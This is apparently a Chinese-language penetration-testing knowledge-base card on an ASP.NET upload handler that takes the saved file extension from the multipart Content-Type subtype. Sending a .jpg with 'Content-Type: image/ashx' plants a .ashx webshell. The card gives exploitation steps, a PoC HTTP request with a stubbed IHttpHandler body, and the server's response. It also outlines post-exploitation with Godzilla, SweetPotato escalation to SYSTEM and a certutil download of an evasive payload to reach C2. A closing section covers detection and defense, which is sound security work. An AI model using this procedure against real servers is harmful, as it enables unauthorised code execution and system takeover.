---
id: web-generic-file-upload-content-type-subtype-extension-ashx
title: Content-Type 子类型决定落盘扩展名：filename 保持 .jpg、改 Content-Type 为 image/ashx 落成 .ashx webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: content-type-subtype-derived-extension-upload
tags:
- file-upload
- aspnet
- ashx
- content-type
- mime
- webshell
- extension
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V897
  verified_at: '2026-11-17T09:03:46+08:00'
  notes: '已对照 content.md 与 21 张图核对：图08 请求 POST /Web/App/handlers/FileHandler.ashx?Operate=Upload&TableId=583&TableName=20210602DA02，part filename=1622575217630.jpg、Content-Type: image/ashx，正文为 <%@ Language="C#" Class="Handler1" %> IHttpHandler 代码；响应 fileName/filePath 为 UploadPath/Images/20210602032508013/306117127.ashx、length 1771、type ashx；图09 Godzilla 连接成功（IIS 应用池权限）。重要修正：原卡多处把改包 Content-Type 误写为 image/aspx 并编造 aspx→ashx 处理器映射，按图08 放大核对实际为 image/ashx（子类型即落盘后缀），已统一改标题/别名/结论/原理/步骤/PoC/检测，并把 PoC 的 operate 改为 Operate。原文未给组件版本，未设 affected_versions。dedup 最高候选为 beesCMS MIME 信任等卡（保留原文件名/仅校验 MIME，mechanism 不同，related），dup-scan 无涉及 pair。未验证点：未复现该 handler 上传。'
url: /docs/web/generic/file-upload/web-generic-file-upload-content-type-subtype-extension-ashx/
draft: false
kb_aliases:
- Content-Type 决定后缀
- image/ashx 上传
- .ashx webshell
- MIME 子类型生成扩展名
- FileHandler.ashx Upload
- ASP.NET handler 上传
---

## 一句话结论

ASP.NET 上传 handler（原文 `/Web/App/handlers/FileHandler.ashx?Operate=Upload`）把 multipart 的 `Content-Type` 当作文件类型事实并据此生成落盘扩展名：filename 仍是 `1622575217630.jpg`，把该 part 的 `Content-Type` 改成 `image/ashx` 后，响应返回的 filePath 变成 `/UploadPath/Images/20210602032508013/306117127.ashx`，上传内容（`<%@ Language="C#" Class="Handler1" %>` 的 IHttpHandler 代码）随即以 `.ashx` 落盘并被 ASP.NET 解析，Godzilla 连接即获得 IIS 应用池权限的 shell。

## 原理

- **Content-Type 是客户端声明**：multipart 每个 part 的 `Content-Type` 由客户端随意填写，服务端不能把它当作“文件真实类型”。本卡与常见“只校验 MIME 但保留原文件名后缀”不同：服务端直接用 MIME（或其子类型）决定保存扩展名/处理器，文件名的 `.jpg` 只用于展示。
- **子类型到扩展名的映射**：服务端看到 `image/ashx` 后直接取子类型 `ashx` 作为落盘扩展名（图08 请求为 `Content-Type: image/ashx`，响应 fileName/filePath 均为 `306117127.ashx`，二者一致），生成新的随机/时间戳文件名并给脚本后缀；因此改 Content-Type 是绕过后缀限制的关键输入点。
- **为什么能执行**：`.ashx` 是 ASP.NET 的一般处理程序（IHttpHandler），请求该文件时 ASP.NET 编译并执行其中的 `ProcessRequest`；上传的正文就是合法的 `IHttpHandler` 实现（`<%@ Language="C#" Class="Handler1" %>`），访问路径即执行，Godzilla 等工具可将其作为 webshell 管理。
- **上传点来源**：该 handler 路径由应用清单 `manifest.json` 暴露（见关联的 recon 卡），接口参数 `operate=Upload` 与普通业务上传共用，没有额外鉴权。
- **与相邻手法的边界**：MIME 伪造绕过（filename 保留 .php）见 content-type-trust 卡；base64 data URI 按 MIME 子类型生成后缀见 data-uri 卡；本卡的触发形态是 multipart + 服务器按 MIME 生成新文件名后缀，PoC 与落点均不同。

## 触发条件

- 上传接口接受 multipart，服务端用 `Content-Type` 判断类型并据此决定落盘扩展名（黑盒表现为：filename 为图片后缀但响应路径变成脚本后缀）。
- 上传目录位于 Web 根下且允许脚本执行（ASP.NET 解析 `.ashx`）。
- 客户端可控制 part 的 `Content-Type`（Burp 改包即可）。
- 服务端未对内容做解码/二次校验，也未强制安全后缀白名单。

## 利用步骤

1. 正常上传一张图片，记录响应 JSON 中的 `filePath`/`fileName` 规则（原文返回 `/UploadPath/Images/<日期>/<随机>.jpg` 类路径）。
2. 抓取上传请求，把 filename 保持为 `.jpg`，将 part 的 `Content-Type` 改为脚本 MIME（原文 `image/ashx`）。
3. 请求体放入 ASP.NET handler 代码，例如 `<%@ Language="C#" Class="Handler1" %> public class Handler1 : System.Web.IHttpHandler { ... }`。
4. 发送后观察响应 `filePath`：若变成与 MIME 子类型一致的脚本后缀（原文为 `.ashx`），说明服务端按 MIME 决定了后缀。
5. 访问该 `.ashx` 路径确认执行；用 Godzilla/蚁剑连接（原文 Godzilla 成功，权限为 IIS 应用池账户）。
6. 进入后渗透：Godzilla 提权模块/SweetPotato 提权到 SYSTEM，再经 certutil 下载免杀载荷上线 C2。

## PoC

```http
POST /Web/App/handlers/FileHandler.ashx?Operate=Upload&TableId=583&TableName=20210602DA02 HTTP/1.1
Host: target:8101
Content-Type: multipart/form-data; boundary=----NoHttpFormBoundary6Vw0Yz3Bc6E
Cookie: ASP_NET_SessionId=...

------NoHttpFormBoundary6Vw0Yz3Bc6E
Content-Disposition: form-data; name="file"; filename="1622575217630.jpg"
Content-Type: image/ashx

<%@ Language="C#" Class="Handler1" %>
public class Handler1 : System.Web.IHttpHandler, System.Web.SessionState.IRequiresSessionState
{
    public void ProcessRequest(HttpContext context) { /* webshell 逻辑 */ }
}
------NoHttpFormBoundary6Vw0Yz3Bc6E--
```

```json
// 响应（节选）
{"rows":[{"filePath":"/UploadPath/Images/20210602032508013/306117127.ashx","fileName":"306117127.ashx","length":"1771","type":"ashx"}]}
```

## 变体与关联

- 对比 [[web-generic-file-upload-content-type-trust-bypass]]、[[web-generic-file-upload-beescms-admin-upload-content-type-trust]]：它们只信 MIME 做校验但保留原始脚本文件名/后缀；本卡是 MIME 直接参与生成落盘后缀（filename 为 .jpg 仍落成 .ashx）。
- 关联：按 MIME 子类型生成后缀的其他载体见 [[web-generic-file-upload-base64-data-uri-extension-jsp]]、[[web-generic-file-upload-base64-data-uri-subtype-php-webshell]]；ASP.NET handler 上传基础见 [[web-generic-file-upload-aspnet-avatar-extension-aspx-webshell]]。
- 关联：上传点由前端 manifest 暴露，见 [[pentest-recon-manifest-json-hidden-page-handler-endpoint]]。
- 边界：服务端若按文件头/解码结果或固定安全后缀保存，改 Content-Type 无效；上传目录禁用 `.ashx`/`.aspx` 执行时即使落盘也不能执行。

## 检测与防御

- 防御：不信任 `Content-Type`；按文件内容（魔数/解码）判断类型，并用服务端随机名 + 固定安全后缀保存；上传目录禁止脚本执行（ASP.NET 移除 handler 映射或独立静态目录）。
- 防御：对上传接口做鉴权与类型白名单（精确 MIME + 后缀双重校验），禁止 `image/aspx` 这类非标准 MIME。
- 检测：multipart 中出现 `image/ashx`（原文取值）、`image/aspx` 等非标准 MIME 且 filename 为图片后缀；响应返回脚本后缀路径；上传目录新增 `.ashx/.aspx` 文件及随后访问。
- 检测：Godzilla/蚁剑等工具对 `.ashx` 的交互流量、IIS 应用池进程异常创建 cmd/powershell/certutil 子进程。
